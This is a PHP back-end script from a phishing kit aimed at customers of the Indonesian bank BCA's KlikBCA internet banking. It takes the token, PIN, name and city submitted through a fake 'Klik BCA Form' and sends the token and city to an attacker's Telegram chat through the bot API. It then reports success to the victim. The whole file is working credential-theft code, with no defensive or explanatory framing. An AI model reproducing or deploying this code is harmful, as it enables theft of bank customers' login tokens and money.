<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia
include "./send.php";

// Ambil data dari form
$token = isset($_POST['token']) ? htmlspecialchars($_POST['token']) : '';
$pin = isset($_POST['pin']) ? htmlspecialchars($_POST['pin']) : '';
$nama = isset($_POST['nama']) ? htmlspecialchars($_POST['nama']) : '';
$kota = isset($_POST['kota']) ? htmlspecialchars($_POST['kota']) : '';

// Format pesan
$message = "
*𝐊𝐥𝐢𝐤 𝐁𝐂𝐀 𝐅𝐨𝐫𝐦*

• 𝐓𝐨𝐤𝐞𝐧 : $token

• 𝑲𝒐𝒕𝒂 : $kota
";

// Fungsi untuk mengirim pesan ke Telegram
function sendMessage($telegram_id, $message, $id_bot) {
    $url = "https://api.telegram.org/bot" . $id_bot . "/sendMessage";
    $data = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'markdown'
    ];

    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POSTFIELDS => http_build_query($data),
        CURLOPT_TIMEOUT => 10,
        CURLOPT_SSL_VERIFYPEER => true
    ]);
    
    $result = curl_exec($ch);
    curl_close($ch);
    
    return $result;
}

// Kirim pesan ke Telegram
sendMessage($telegram_id, $message, $id_bot);

header('Content-Type: application/json');
echo json_encode(['status' => 'success', 'message' => 'Data berhasil dikirim']);
exit;
?>
